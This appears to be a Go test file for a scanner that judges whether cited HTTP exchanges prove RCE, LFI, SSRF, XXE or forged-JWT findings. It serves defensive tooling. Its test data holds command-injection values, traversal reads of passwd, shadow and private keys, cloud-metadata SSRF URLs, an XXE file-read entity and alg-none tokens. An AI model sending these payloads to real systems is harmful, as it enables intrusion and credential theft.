		{"the first line of the output", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"hostname%3Becho+kq7wz3m", 200, "bad host hostname;echo kq7wz3m\nweb01.corp.test")}},
		{"the output in capitals", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m\nKQ7WZ3M")}},
		{"the echo in capitals, the output in small letters", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+KQ7WZ3M", 200, "bad host 10.0.0.1;echo KQ7WZ3M\nkq7wz3m")}},
		{"one of two is only the echo", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m"), cite("proof", at+"a%3Bls", 200, "x")}},
		{"no echo", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "pong")}},
		{"only a baseline", "RCE", impactDoubt, []citedExchange{base}},

		{"a list of files", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Bls+-la", 200, "total 8\ndrwxr-xr-x 2 www-data www-data 4096 Jan 1 00:00 .\n")}},
		{"the kernel", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Buname+-a", 200, "Linux web1 5.15.0-91-generic #101 SMP x86_64 GNU/Linux")}},
		{"a page that only begins with the word", "RCE", impactOK, []citedExchange{base, cite("proof", at+"print(%27kq7wz3m%27)", 200, "<h3>Printed result</h3><pre>kq7wz3m</pre>")}},
		{"the echo of the command in another form", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m, sent as ECHO kq7wz3m")}},
		{"the echo of the command with another sign", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"a%3Becho+kq7wz3m", 200, "bad host a;echo kq7wz3m, sent as echo: kq7wz3m")}},
		{"marker right behind a changed echo", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Becho+kq7wz3m", 200, "ECHO kq7wz3mkq7wz3m")}},
		{"the echo, the baseline sent a part of it", "RCE", impactRefuse, []citedExchange{cite("baseline", at+"10.0.0.1%3Becho+", 200, "pong"), cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m")}},
		{"the echo, with many cookies", "RCE", impactRefuse, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m", "req:Cookie", cookies)}},
		{"the echo of a pipe before the marker", "RCE", impactRefuse, []citedExchange{base, cite("proof", at+"10.0.0.1%7Cecho+kq7wz3m", 200, "bad host 10.0.0.1|echo kq7wz3m")}},
		{"id in the request and in the output", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a+uid%3D0(root)+gid%3D0+b", 200, "bad host uid=0(root) gid=0\nuid=33(www-data) gid=33(www-data)")}},
		{"output of a supporting exchange", "RCE", impactDoubt, []citedExchange{base, cite("supporting", at+"a%3Bid", 200, "uid=33(www-data) gid=33(www-data)"), cite("proof", at+"b", 200, "pong")}},
		{"marker of a supporting exchange", "RCE", impactDoubt, []citedExchange{base, cite("supporting", at+"10.0.0.1%3Becho+kq7wz3m", 200, "kq7wz3m"), cite("proof", at+"b", 200, "pong")}},
		{"delay of supporting exchanges", "RCE", impactDoubt, []citedExchange{base, base, supporting(slow(5080)), supporting(slow(5110)), timed(cite("proof", "https://app.test/a?b=1&c=2", 200, "x"), 60)}},
		{"only the echo in a header", "RCE", impactRefuse, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 302, "", "Location", "/error?host=10.0.0.1%3Becho+kq7wz3m")}},
		{"marker in a changed echo and in the output", "RCE", impactOK, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "ECHO kq7wz3m "+strings.Repeat("-", 80)+" kq7wz3m")}},
		{"an account name that another value holds", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"a%3Bwhoami&u=www-data", 200, "pong\nwww-data\n")}},
	})
}

func TestImpactLFI(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/view?file="
	normal := cite("baseline", at+"help.txt", 200, "Welcome to the help of the shop")
	missing := cite("baseline", at+"nope", 404, "File not found")
	soft := cite("baseline", at+"nope", 200, "Sorry, the file does not exist")
	notes := "internal notes: rotate the keys on monday"
	long := "<p>"
	for i := range 200 {
		long += fmt.Sprintf("w%c%c ", 'a'+i/26, 'a'+i%26)
	}
	runImpactTests(t, []impactTest{
		{"passwd", "LFI", impactShown, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, passwd)}},
		{"passwd with a media type", "LFI", impactShown, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, passwd, "Content-Type", "text/plain")}},
		{"a line of passwd", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, "root:x:0:0:root:/root:/bin/bash")}},
		{"passwd for another name", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/group", 200, passwd)}},
		{"boot.ini", "LFI", impactShown, []citedExchange{normal, cite("proof", at+"..\\boot.ini", 200, "[boot loader]\r\ntimeout=30\r\n")}},
		{"win.ini", "Path traversal", impactShown, []citedExchange{normal, cite("proof", at+"..\\win.ini", 200, "; for 16-bit app support\n[fonts]")}},
		{"source", "LFI", impactOK, []citedExchange{cite("proof", at+"index.php", 200, "<?php\nrequire 'x';")}},
		{"encoded source", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"php://filter", 200, base64.StdEncoding.EncodeToString([]byte("<?php\nrequire 'x';")))}},
		{"class file", "LFI", impactOK, []citedExchange{cite("proof", at+"../A.class", 200, "\xca\xfe\xba\xbe\x00\x00")}},
		{"source of a path outside", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../index.php", 200, "<?php\nrequire 'x';")}},
		{"private key", "Arbitrary file read", impactOK, []citedExchange{missing, cite("proof", at+"../id_rsa", 200, "-----BEGIN RSA PRIVATE KEY-----\nx")}},
		{"the baseline has the same", "LFI", impactDoubt, []citedExchange{cite("baseline", at+"help.txt", 200, "<?php\n tutorial"), cite("proof", at+"about.txt", 200, "<?php\n tutorial two")}},
		{"a filter in place of the file", "Path traversal", impactDoubt, []citedExchange{missing, cite("proof", at+"../../etc/passwd", 200, "Your request was blocked")}},
		{"other content than a missing path", "Path traversal", impactOK, []citedExchange{missing, cite("proof", at+"../notes.txt", 200, notes)}},
		{"other content than a soft 404", "Path traversal", impactOK, []citedExchange{soft, cite("proof", at+"../notes.txt", 200, notes)}},
		{"content without a control", "Path traversal", impactDoubt, []citedExchange{cite("proof", at+"../notes.txt", 200, notes)}},
		{"content of a path inside", "Path traversal", impactDoubt, []citedExchange{missing, cite("proof", at+"notes.txt", 200, notes)}},
		{"content next to another file", "Path traversal", impactDoubt, []citedExchange{normal, cite("proof", at+"../notes.txt", 200, notes)}},
		{"the control has another method", "Path traversal", impactDoubt, []citedExchange{post(missing, ""), cite("proof", at+"../notes.txt", 200, notes)}},
		{"the control differs in two values", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"nope&a=1", 404, "File not found"), cite("proof", at+"../notes.txt&a=2", 200, notes)}},
		{"longer path", "Path traversal", impactOK, []citedExchange{cite("baseline", "https://app.test/app/nope", 404, "File not found"), cite("proof", "https://app.test/app/../../notes", 200, notes)}},
		{"almost the page of the missing path", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"nope", 200, long+" not found"), cite("proof", at+"../notes.txt", 200, long)}},
		{"an error with other content", "Path traversal", impactDoubt, []citedExchange{missing, cite("proof", at+"../notes.txt", 500, notes)}},
		{"another text about a missing file", "Path traversal", impactDoubt, []citedExchange{soft, cite("proof", at+"../notes.txt", 200, "Permission denied for this place")}},
		{"a path of the application itself", "Path traversal", impactDoubt, []citedExchange{cite("baseline", "https://app.test/app/x/nope", 404, "File not found"), cite("proof", "https://app.test/app/notes", 200, notes)}},
		{"outside in the path", "Path traversal", impactOK, []citedExchange{cite("baseline", "https://app.test/app/nope", 404, "File not found"), cite("proof", "https://app.test/app/..%2F..%2Fnotes", 200, notes)}},
		{"outside in a value that both have", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"nope&d=../", 404, "File not found"), cite("proof", at+"notes&d=../", 200, notes)}},
		{"sent to the file", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../notes.txt", 302, "", "Location", "/tmp/1")}},
		{"callback", "LFI", impactOK, []citedExchange{called(cite("proof", at+"//x.test/a", 200, "x"), 1)}},

		{"not found", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 404, "File not found")}},
		{"not found, blind", "Blind LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 404, "")}},
		{"only one of two is refused", "Path traversal", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 403, ""), cite("proof", at+"../../etc/hosts", 200, "x")}},
		{"refused, another request is not", "Path traversal", impactRefuse, []citedExchange{cite("baseline", at+"nope&z=1", 404, "no"), cite("proof", at+"../../etc/passwd", 403, "")}},
		{"opened like a missing path", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"nope", 500, "failed to open stream"), cite("proof", at+"../../etc/shadow", 500, "failed to open stream")}},
		{"content next to a page with the word that it got", "Path traversal", impactOK, []citedExchange{cite("baseline", at+"forbidden", 200, "forbidden"), cite("proof", at+"../notes.txt", 200, notes)}},
		{"a file with its type", "Path traversal", impactShown, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, passwd, "Content-Type", "text/plain")}},
		{"not found, like a missing path", "LFI", impactRefuse, []citedExchange{missing, cite("proof", at+"../../etc/passwd", 404, "File not found")}},
		{"a page for a missing thing that holds the file", "LFI", impactDoubt, []citedExchange{cite("baseline", at+"en", 404, "<h1>Not found</h1>"), cite("proof", at+"../app.yml", 404, "<h1>Not found</h1><pre>password: Winter2024!</pre>")}},
		{"a refusal that holds the file", "LFI", impactDoubt, []citedExchange{cite("proof", at+"../app.yml", 403, "<h1>Forbidden</h1><pre>password: Winter2024!</pre>")}},
		{"two refusals that tell which file is there", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/shadow", 403, ""), cite("proof", at+"../../etc/nope", 404, "")}},
		{"a refusal, where a missing path gets an apology", "LFI", impactDoubt, []citedExchange{soft, cite("proof", at+"../../etc/shadow", 403, "")}},
		{"a refusal, another page has another one", "LFI", impactRefuse, []citedExchange{cite("baseline", "https://app.test/help?file=nope", 404, ""), cite("proof", at+"../../etc/shadow", 403, "")}},
		{"two equal refusals", "LFI", impactRefuse, []citedExchange{normal, cite("proof", at+"../../etc/shadow", 403, ""), cite("proof", at+"../../etc/nope", 403, "")}},
		{"empty", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, "")}},
		{"soft 404", "LFI", impactRefuse, []citedExchange{soft, cite("proof", at+"../../etc/passwd", 200, "Sorry, the file does not exist")}},
		{"soft 404 that repeats the path", "LFI", impactRefuse, []citedExchange{cite("baseline", at+"nope", 200, "nope does not exist"), cite("proof", at+"../../etc/passwd", 200, "../../etc/passwd does not exist")}},
		{"empty, blind", "Blind LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, "")}},
		{"one proof with content", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 404, "File not found"), cite("proof", at+"../notes.txt", 200, notes)}},
		{"the same file on another way, which speaks of missing things", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"help.txt", 200, "Uploads are not allowed"), cite("proof", at+"x/../help.txt", 200, "Uploads are not allowed")}},
		{"like a request without a path", "LFI", impactRefuse, []citedExchange{cite("baseline", at, 404, "File not found"), cite("proof", at+"../../etc/passwd", 404, "File not found")}},
		{"the same file on another way", "Path traversal", impactDoubt, []citedExchange{normal, cite("proof", at+"x/../help.txt", 200, "Welcome to the help of the shop")}},
		{"the application opened the path", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../../etc/shadow", 404, "include(/etc/shadow): failed to open stream: Permission denied")}},
		{"an error with content", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../notes.txt", 404, notes)}},
		{"refused, a missing path is not", "LFI", impactDoubt, []citedExchange{missing, cite("proof", at+"../../etc/shadow", 403, "Forbidden")}},
		{"refused like a missing path", "LFI", impactRefuse, []citedExchange{cite("baseline", at+"nope", 403, "Not allowed: nope"), cite("proof", at+"../../etc/shadow", 403, "Not allowed: ../../etc/shadow")}},
		{"refused in other words than a missing path", "LFI", impactDoubt, []citedExchange{cite("baseline", at+"nope", 403, "Not allowed: nope"), cite("proof", at+"../../etc/shadow", 403, "Forbidden")}},
		{"the system refuses the file", "LFI", impactDoubt, []citedExchange{soft, cite("proof", at+"../../etc/shadow", 403, "Permission denied: '/etc/shadow'")}},
		{"the path is a directory", "LFI", impactDoubt, []citedExchange{soft, cite("proof", at+"../../etc", 404, "not found: Is a directory")}},
		{"the error of a parser", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../users.txt", 400, "cannot load the import: unexpected 's' in svc_backup:Winter2024!")}},
		{"a server error", "LFI", impactDoubt, []citedExchange{normal, cite("proof", at+"../notes.txt", 500, "")}},
		{"only a baseline", "LFI", impactDoubt, []citedExchange{normal}},

		{"passwd without a baseline", "LFI", impactOK, []citedExchange{cite("proof", at+"../../etc/passwd", 200, passwd)}},
		{"passwd, another value differs too", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd&a=b", 200, passwd)}},
		{"passwd, added empty parameter", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd&example=", 200, passwd)}},
		{"passwd, both have empty parameter", "LFI", impactShown, []citedExchange{cite("baseline", at+"help.txt&example=", 200, "help"), cite("proof", at+"../../etc/passwd&example=", 200, passwd)}},
		{"passwd, baseline parameter is empty", "LFI", impactShown, []citedExchange{cite("baseline", at, 200, "help"), cite("proof", at+"../../etc/passwd", 200, passwd)}},
		{"passwd, different cookie identity", "LFI", impactOK, []citedExchange{cite("baseline", at+"help.txt", 200, "help", "req:Cookie", "sid=A"), cite("proof", at+"../../etc/passwd", 200, passwd, "req:Cookie", "sid=B")}},
		{"passwd, added authorization", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, passwd, "req:Authorization", "Bearer tok")}},
		{"passwd, same identity with browser differences", "LFI", impactShown, []citedExchange{cite("baseline", at+"help.txt", 200, "help", "req:Cookie", "sid=A", "req:User-Agent", "Mozilla/5.0"), cite("proof", at+"../../etc/passwd", 200, passwd, "req:Cookie", "sid=A", "req:User-Agent", "curl/8.0")}},
		{"passwd as an address", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"file:///etc/passwd", 200, passwd)}},
		{"passwd by its plain path", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"/etc/passwd", 200, passwd)}},
		{"passwd of a path inside", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"passwd", 200, passwd)}},
		{"an article about passwd", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd%00", 200, "The file passwd: "+passwd)}},
		{"shadow", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/shadow", 200, "root:$6$abcdefgh$0123456789:19500:0:99999:7:::")}},
		{"encoded passwd", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, `{"data":"`+base64.StdEncoding.EncodeToString([]byte("root:x:0:0:root:/root:/bin/bash"))+`"}`, "Content-Type", "application/json")}},
		{"a long file with a note at its end", "Path traversal", impactOK, []citedExchange{missing, cite("proof", at+"../notes.txt", 200, strings.Repeat("a line \n", maxImpactNotice/8)+"not found")}},
		{"a file with a note", "Path traversal", impactDoubt, []citedExchange{missing, cite("proof", at+"../notes.txt", 200, strings.Repeat("a line \n", maxImpactNotice/8-2)+"not found")}},
		{"a request that writes", "Path traversal", impactDoubt, []citedExchange{post(cite("proof", "https://app.test/up?name=../a", 201, ""), "x")}},
		{"a request that writes is refused", "Path traversal", impactDoubt, []citedExchange{post(cite("proof", "https://app.test/up?name=../a", 400, "Invalid file name"), "x")}},
		{"a request that writes finds nothing", "Path traversal", impactDoubt, []citedExchange{post(cite("proof", "https://app.test/up?name=../a", 404, ""), "x")}},
		{"content next to an empty answer", "Path traversal", impactOK, []citedExchange{cite("baseline", at+"nope", 200, ""), cite("proof", at+"../notes.txt", 200, notes)}},
		{"content next to a redirect", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"nope", 302, "", "Location", "/"), cite("proof", at+"../notes.txt", 200, notes)}},
		{"content of a supporting exchange", "Path traversal", impactDoubt, []citedExchange{missing, cite("supporting", at+"../notes.txt", 200, notes), cite("proof", at+"b", 200, "x")}},
		{"content next to a refusal in other words", "Path traversal", impactOK, []citedExchange{cite("baseline", at+"nope", 404, "oops"), cite("proof", at+"../notes.txt", 200, notes)}},
		{"content next to a bad request", "Path traversal", impactOK, []citedExchange{cite("baseline", at+"nope", 400, "oops"), cite("proof", at+"../notes.txt", 200, notes)}},
		{"empty, next to a missing path", "Path traversal", impactDoubt, []citedExchange{missing, cite("proof", at+"../notes.txt", 200, "")}},
		{"empty like a missing path", "Path traversal", impactDoubt, []citedExchange{cite("baseline", at+"nope", 200, ""), cite("proof", at+"../notes.txt", 200, "")}},
		{"content that speaks of a missing thing", "Path traversal", impactDoubt, []citedExchange{normal, cite("proof", at+"../notes.txt", 200, "the key was not found")}},
		{"refused without a text", "LFI", impactRefuse, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 404, "")}},
		{"refused by a filter", "LFI", impactRefuse, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 400, "Your request was blocked")}},
		{"an article about win.ini", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"..\\WIN.INI", 200, "The file win.ini: ; for 16-bit app support\n[fonts]")}},
		{"a page around the file", "LFI", impactOK, []citedExchange{normal, cite("proof", at+"../../etc/passwd", 200, "<pre>"+passwd+"</pre>")}},
		{"an article on the route of the same name", "LFI", impactOK, []citedExchange{cite("baseline", "https://app.test/passwd?file=a", 200, "x"), cite("proof", "https://app.test/passwd?file=../../etc/passwd", 200, "The file passwd: "+passwd)}},
		{"a separator is not cut out of the file", "LFI", impactShown, []citedExchange{cite("baseline", at+"a&sep=:", 200, "x"), cite("proof", at+"../../etc/passwd&sep=:", 200, passwd)}},
		{"a class file of a supporting exchange", "LFI", impactDoubt, []citedExchange{cite("supporting", at+"../A.class", 200, "\xca\xfe\xba\xbe\x00\x00"), cite("proof", at+"b", 200, "x")}},
	})
	head := cite("proof", at+"../../etc/passwd", 200, "", "Content-Length", "1822")
	head.Method = "HEAD"
	runImpactTests(t, []impactTest{{"HEAD has no body", "LFI", impactDoubt, []citedExchange{normal, head}}})
}

func TestImpactSSRFAndXXE(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/fetch?url="
	const login = "Please log in to continue"
	base := called(cite("baseline", at+"https%3A%2F%2Fapp.test%2Flogo.png", 200, "image"), 0)
	xml := func(status int, body string, n int) citedExchange {
		return called(post(cite("proof", "https://app.test/import", status, body), `<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><a>&b;</a>`, "Content-Type", "application/xml"), n)
	}
	runImpactTests(t, []impactTest{
		{"callback", "SSRF", impactOK, []citedExchange{base, called(cite("proof", at+"http%3A%2F%2Fx.test%2F1", 200, "ok"), 1)}},
		{"callback of the baseline", "SSRF", impactDoubt, []citedExchange{called(base, 1), called(cite("proof", at+"http%3A%2F%2Fx.test%2F1", 200, "ok"), 0)}},
		{"credentials that can be made for the page", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F169.254.169.254%2Fx", 200, metadata)}},
		{"the list of the metadata", "SSRF", impactShown, []citedExchange{base, cite("proof", at+"http%3A%2F%2F169.254.169.254%2Flatest%2F", 200, "ami-id\nami-launch-index\nhostname")}},
		{"a word of the metadata", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F169.254.169.254%2Flatest%2F", 200, "How to read ami-id and more")}},
		{"the status of Redis", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F127.0.0.1%3A6379%2F", 200, "# Server\r\nredis_version:7.2.4\r\n")}},
		{"banner", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F127.0.0.1%3A22", 502, "bad answer: SSH-2.0-OpenSSH_9.6")}},
		{"metadata by name", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2Fmetadata.google.internal%2Fx", 200, "computeMetadata/v1/")}},
		{"the list of the metadata with its type", "SSRF", impactShown, []citedExchange{base, cite("proof", at+"http%3A%2F%2F169.254.169.254%2F", 200, "ami-id\nhostname", "Content-Type", "text/plain")}},
		{"a service that the request does not name", "SSRF", impactOK, []citedExchange{cite("baseline", "https://app.test/api", 200, "x"), cite("proof", "https://app.test/api/v1/pods", 200, `{"kind":"PodList"}`)}},
		{"banner of the baseline too", "SSRF", impactDoubt, []citedExchange{cite("baseline", at+"a", 200, "SSH-2.0-OpenSSH_9.6"), cite("proof", at+"http%3A%2F%2F127.0.0.1%3A22", 200, "SSH-2.0-OpenSSH_9.6")}},
		{"file through XXE", "XXE", impactOK, []citedExchange{xml(200, "<a>root:x:0:0:root:/root:/bin/sh</a>", 0)}},
		{"callback through XXE", "XXE", impactOK, []citedExchange{xml(200, "", 1)}},
		{"no callback", "SSRF", impactDoubt, []citedExchange{base, called(cite("proof", at+"http%3A%2F%2Fx.test%2F1", 200, "ok"), 0)}},
		{"no callback, blind", "Blind SSRF", impactDoubt, []citedExchange{called(cite("proof", at+"http%3A%2F%2Fx.test%2F1", 200, ""), 0)}},
		{"no callback through XXE", "XXE", impactDoubt, []citedExchange{xml(200, "", 0)}},

		{"asked to log in", "SSRF", impactDoubt, []citedExchange{called(cite("proof", at+"http%3A%2F%2F127.0.0.1%2F", 401, login), 0)}},
		{"asked to log in, XXE", "XXE", impactDoubt, []citedExchange{xml(401, login, 0)}},
		{"a 403 of the inner service", "SSRF", impactDoubt, []citedExchange{called(cite("proof", at+"http%3A%2F%2F127.0.0.1%2F", 403, "nginx"), 0)}},
		{"only a baseline that asks to log in", "SSRF", impactDoubt, []citedExchange{called(cite("baseline", at+"http%3A%2F%2F127.0.0.1%2F", 401, login), 0)}},
		{"only a baseline", "SSRF", impactDoubt, []citedExchange{base}},

		{"metadata without a baseline", "SSRF", impactOK, []citedExchange{cite("proof", at+"http%3A%2F%2F169.254.169.254%2Fx", 200, "ami-id\nhostname")}},
		{"metadata of the baseline too", "SSRF", impactDoubt, []citedExchange{base, cite("baseline", at+"a", 200, "ami-id\nhostname"), cite("proof", at+"http%3A%2F%2F169.254.169.254%2Fx", 200, "ami-id\nhostname")}},
		{"metadata, another value differs too", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F169.254.169.254%2Fx&a=b", 200, "ami-id\nhostname")}},
		{"an article about the metadata", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F169.254.169.254%2F", 200, "The answer of 169.254.169.254:\nami-id\nhostname")}},
		{"a public page about the metadata", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"https%3A%2F%2Fdocs.x.test%2F", 200, "ami-id\nhostname")}},
		{"a token of the metadata", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2Fmetadata.google.internal%2Fx", 200, `{"access_token":"ya29.abc"}`)}},
		{"a file", "SSRF", impactShown, []citedExchange{base, cite("proof", at+"file%3A%2F%2F%2Fetc%2Fpasswd", 200, passwd)}},
		{"a page around the file", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"file%3A%2F%2F%2Fetc%2Fpasswd", 200, "file: "+passwd)}},
		{"passwd of an address without a file", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F127.0.0.1%2F", 200, passwd)}},
		{"a service for the address of a file", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"file%3A%2F%2F%2Fetc%2Fpasswd", 200, "SSH-2.0-OpenSSH_9.6")}},
		{"file through XXE next to a baseline", "XXE", impactShown, []citedExchange{post(cite("baseline", "https://app.test/import", 200, "<a>x</a>"), "<a>x</a>", "Content-Type", "application/xml"), xml(200, passwd, 0)}},
		{"an inner page where a closed port fails", "SSRF", impactOK, []citedExchange{cite("baseline", at+"http%3A%2F%2F127.0.0.1%3A1%2F", 502, "connection refused"), cite("proof", at+"http%3A%2F%2F127.0.0.1%3A8080%2F", 200, "<title>Dashboard</title>")}},
		{"an inner page where another one is empty", "SSRF", impactOK, []citedExchange{cite("baseline", at+"a", 200, ""), cite("proof", at+"http%3A%2F%2F10.0.0.5%2F", 200, "<title>Dashboard</title>")}},
		{"an inner page next to a bad request", "SSRF", impactOK, []citedExchange{cite("baseline", at+"a", 400, "x"), cite("proof", at+"http%3A%2F%2F10.0.0.5%2F", 200, "<title>Dashboard</title>")}},
		{"an inner page where another one has content", "SSRF", impactDoubt, []citedExchange{base, cite("proof", at+"http%3A%2F%2F10.0.0.5%2F", 200, "<title>Dashboard</title>")}},
		{"an inner page of a supporting exchange", "SSRF", impactDoubt, []citedExchange{cite("baseline", at+"a", 502, "x"), cite("supporting", at+"http%3A%2F%2F10.0.0.5%2F", 200, "<title>Dashboard</title>"), cite("proof", at+"http%3A%2F%2Fx.test%2F", 200, "x")}},
		{"a page outside where another one fails", "SSRF", impactDoubt, []citedExchange{cite("baseline", at+"a", 502, "x"), cite("proof", at+"http%3A%2F%2Fx.test%2F", 200, "<title>Dashboard</title>")}},
		{"an inner address that fails", "SSRF", impactDoubt, []citedExchange{cite("baseline", at+"a", 502, "x"), cite("proof", at+"http%3A%2F%2F10.0.0.5%2F", 502, "y")}},
		{"a page about an inner port", "SSRF", impactOK, []citedExchange{base, cite("proof", at+"http%3A%2F%2F127.0.0.1%3A6379%2F", 200, "The port of 127.0.0.1 answers\nredis_version:7.2.4")}},
		{"an inner page, the one that fails differs in two values", "SSRF", impactDoubt, []citedExchange{cite("baseline", at+"a&b=1", 502, "x"), cite("proof", at+"http%3A%2F%2F10.0.0.5%2F&b=2", 200, "<title>Dashboard</title>")}},
	})
}

func testJWT(alg, claims, signature string) string {
	enc := base64.RawURLEncoding.EncodeToString
	return enc([]byte(`{"alg":"`+alg+`","typ":"JWT"}`)) + "." + enc([]byte(claims)) + "." + signature
}

func TestImpactJWT(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/api/me"
	const sig = "c2lnbmF0dXJlLW9mLXRoZS1pc3N1ZXI"
	issued := testJWT("RS256", `{"sub":"bob","role":"user"}`, sig)
	none := testJWT("none", `{"sub":"bob","role":"admin"}`, "")
	changed := testJWT("RS256", `{"sub":"bob","role":"admin"}`, sig)
	confused := testJWT("HS256", `{"sub":"bob","role":"admin"}`, "b3RoZXItc2lnbmF0dXJlLW9mLW1pbmU")
	with := func(role, token string, status int, body string) citedExchange {
		return cite(role, at, status, body, "req:Authorization", "Bearer "+token)
	}
	const data = `{"name":"alice","role":"admin"}`
	anon := cite("baseline", at, 401, "Unauthorized")
	runImpactTests(t, []impactTest{
		{"alg none", "JWT signature not checked", impactOK, []citedExchange{anon, with("proof", none, 200, data)}},
		{"reused signature", "JWT signature not checked", impactOK, []citedExchange{anon, with("baseline", issued, 200, `{"name":"bob"}`), with("proof", changed, 200, data)}},
		{"other algorithm", "JWT algorithm confusion", impactOK, []citedExchange{anon, with("baseline", issued, 200, `{"name":"bob"}`), with("proof", confused, 200, data)}},
		{"a broken token as the control", "CWE-347", impactOK, []citedExchange{with("baseline", issued+"x", 401, "bad token"), with("proof", none, 200, data)}},
		{"a control sent to the login", "CWE-347", impactOK, []citedExchange{cite("baseline", at, 302, "", "Location", "/login"), with("proof", none, 200, data)}},
		{"token in a cookie", "CWE-347", impactOK, []citedExchange{anon, cite("proof", at, 200, data, "req:Cookie", "session="+none)}},
		{"with the session of the refused request", "CWE-347", impactOK, []citedExchange{cite("baseline", at, 401, "x", "req:Cookie", "a=1; sid=abcdef"),
			cite("proof", at, 200, data, "req:Cookie", "sid=abcdef; a=1", "req:Authorization", "Bearer "+none)}},
		{"a session can open the route too", "CWE-347", impactOK, []citedExchange{anon,
			cite("proof", at, 200, data, "req:Cookie", "sid=abcdef", "req:Authorization", "Bearer "+none)}},
		{"two kinds of token", "CWE-347", impactOK, []citedExchange{anon, with("baseline", issued, 200, `{"name":"bob"}`),
			cite("proof", at, 200, data, "req:Authorization", "Bearer "+testJWT("RS256", `{"sub":"eve"}`, "YW5vdGhlci1zaWduYXR1cmUtMQ"), "req:Cookie", "session="+confused)}},
		{"nothing says who made it", "CWE-347", impactOK, []citedExchange{anon, with("proof", confused, 200, data)}},
		{"control of another route", "CWE-347", impactDoubt, []citedExchange{cite("baseline", "https://app.test/other", 401, ""), with("proof", none, 200, data)}},
		{"no control", "CWE-347", impactDoubt, []citedExchange{with("proof", none, 200, data)}},
		{"public route", "CWE-347", impactDoubt, []citedExchange{cite("baseline", at, 200, data), with("proof", none, 200, data)}},
		{"public route, once refused", "CWE-347", impactDoubt, []citedExchange{cite("baseline", at, 200, data), anon, with("proof", none, 200, data)}},
		{"a page with too much to compare", "CWE-347", impactOK, []citedExchange{anon, cite("baseline", at, 200, heavyJSON()), with("proof", none, 200, heavyJSON())}},
		{"refused in the text", "CWE-347", impactDoubt, []citedExchange{anon, with("proof", none, 200, `{"error":"invalid token"}`)}},
		{"a redirect is not the content", "CWE-347", impactDoubt, []citedExchange{anon, with("proof", none, 302, "moved")}},
